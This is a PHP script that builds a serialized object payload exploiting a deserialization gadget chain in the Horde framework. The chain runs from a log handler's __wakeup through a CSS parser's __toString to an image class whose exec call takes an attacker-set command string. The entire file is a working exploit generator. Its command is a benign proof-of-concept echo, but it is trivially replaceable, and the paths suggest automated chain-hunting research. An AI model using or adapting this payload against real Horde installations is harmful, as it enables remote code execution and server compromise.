<?php
/**
 * PHP deserialization-chain payload generator
 * project: horde  chain: rce-conv
 * chain: E1 `Horde_Log_Handler_Stream::__wakeup → @fopen($obj)` coercion → `Horde_CssMinify_CssParser::__toString` → `_minify` → import `[Horde_Image_Im, executeConvertCmd] → exec($this->_convert.' '.$cmd.' 2>&1')` — `image/lib/Horde/Image/Im.php:723
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-conv.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Horde_Log_Handler_Stream {
    public $_streamOrUrl;
    public $_mode;
    public $_stream;
}

#[\AllowDynamicProperties]
class Horde_CssMinify_CssParser {
    public $_data;
    public $_opts;
}

#[\AllowDynamicProperties]
class Horde_Image_Im {
    public $_params;
    public $_background;
    public $_capabilities;
    public $_data;
    public $_logger;
    public $_width;
    public $_height;
    public $_tmpdir;
    public $_loadedEffects;
    public $_type;
    public $_context;
    public $_operations;
    public $_postSrcOperations;
    public $_toClean;
    public $_convert;
    public $_identify;
    public $_pages;
    public $_currentPage;
}

#[\AllowDynamicProperties]
class Horde_Support_Stub {
}

#[\AllowDynamicProperties]
class Horde_Log_Logger {
    public $p0;
    public $p1;
    public $p2;
}

#[\AllowDynamicProperties]
class Horde_Log_Handler_Null {
    public $_options;
    public $_filters;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Horde_Log_Handler_Stream'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_streamOrUrl", "\x00*\x00_mode", "\x00*\x00_stream"];
$v2 = (new \ReflectionClass('Horde_CssMinify_CssParser'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00_data", "\x00*\x00_opts"];
setp($v2, "_data", ["" => "/data/phpggc-hunt/projects/horde/exh/gen/../payloads/imp-rce-conv.css"]);
$v7 = (new \ReflectionClass('Horde_Image_Im'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00_params", "\x00*\x00_background", "\x00*\x00_capabilities", "\x00*\x00_data", "\x00*\x00_logger", "\x00*\x00_width", "\x00*\x00_height", "\x00*\x00_tmpdir", "\x00*\x00_loadedEffects", "\x00*\x00_type", "\x00*\x00_context", "\x00*\x00_operations", "\x00*\x00_postSrcOperations", "\x00*\x00_toClean", "\x00*\x00_convert", "\x00*\x00_identify", "\x00Horde_Image_Im\x00_pages", "\x00Horde_Image_Im\x00_currentPage"];
setp($v7, "_params", []);
setp($v7, "_background", "white");
setp($v7, "_capabilities", [0 => "arc", 1 => "canvas", 2 => "circle", 3 => "crop", 4 => "dashedLine", 5 => "flip", 6 => "grayscale", 7 => "line", 8 => "mirror", 9 => "multipage", 10 => "pdf", 11 => "polygon", 12 => "polyline", 13 => "rectangle", 14 => "resize", 15 => "rotate", 16 => "roundedRectangle", 17 => "sepia", 18 => "text"]);
setp($v7, "_data", null);
$v31 = (new \ReflectionClass('Horde_Support_Stub'))->newInstanceWithoutConstructor();
$v31->__props = [];
setp($v7, "_logger", $v31);
setp($v7, "_width", 0);
setp($v7, "_height", 0);
setp($v7, "_tmpdir", null);
setp($v7, "_loadedEffects", []);
setp($v7, "_type", "png");
setp($v7, "_context", []);
setp($v7, "_operations", []);
setp($v7, "_postSrcOperations", []);
setp($v7, "_toClean", []);
setp($v7, "_convert", "/bin/sh -c 'echo HUNT_E_RCECONV > /data/phpggc-hunt/projects/horde/exh/proof/rce-conv.txt'");
setp($v7, "_identify", null);
setp($v7, "_pages", null);
setp($v7, "_currentPage", 0);
$v46 = (new \ReflectionClass('Horde_Log_Logger'))->newInstanceWithoutConstructor();
$v46->__props = [0, 1, 2];
setp($v46, "p0", 1);
setp($v46, "p1", []);
$v50 = (new \ReflectionClass('Horde_Log_Handler_Null'))->newInstanceWithoutConstructor();
$v50->__props = ["\x00*\x00_options", "\x00*\x00_filters"];
setp($v50, "_options", ["ident" => ""]);
setp($v50, "_filters", []);
setp($v46, "p2", [0 => $v50]);
setp($v2, "_opts", ["import" => [0 => $v7, 1 => "executeConvertCmd"], "logger" => $v46]);
setp($v1, "_streamOrUrl", $v2);
setp($v1, "_mode", "r");
setp($v1, "_stream", null);

echo hunt_ws($v1);
}
